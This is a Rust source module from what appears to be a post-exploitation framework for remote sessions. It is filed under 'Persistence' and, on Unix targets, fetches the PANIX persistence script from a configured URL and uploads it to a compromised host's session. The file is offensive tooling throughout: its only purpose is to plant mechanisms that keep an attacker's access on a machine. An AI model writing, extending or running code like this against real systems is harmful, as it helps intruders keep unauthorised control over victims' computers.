//! Module: upload PANIX persistence script.

use crate::core::App;
use crate::error::Result;
use crate::modules::{upload_url, urls, wrong_os, Module};
use crate::session::Os;

/// Upload PANIX.
pub struct Panix;

impl Module for Panix {
    fn name(&self) -> &'static str {
        "panix"
    }

    fn category(&self) -> &'static str {
        "Persistence"
    }

    fn description(&self) -> &'static str {
        "Upload PANIX"
    }

    fn run(&self, app: &mut App, session_id: u32, _args: &str) -> Result<()> {
        let Some(meta) = app.session_meta(session_id) else {
            return Ok(());
        };
        if meta.os != Some(Os::Unix) {
            return wrong_os(app, "Unix");
        }
        if let Some(url) = urls::url("panix") {
            upload_url(app, session_id, url, None);
        }
        Ok(())
    }
}
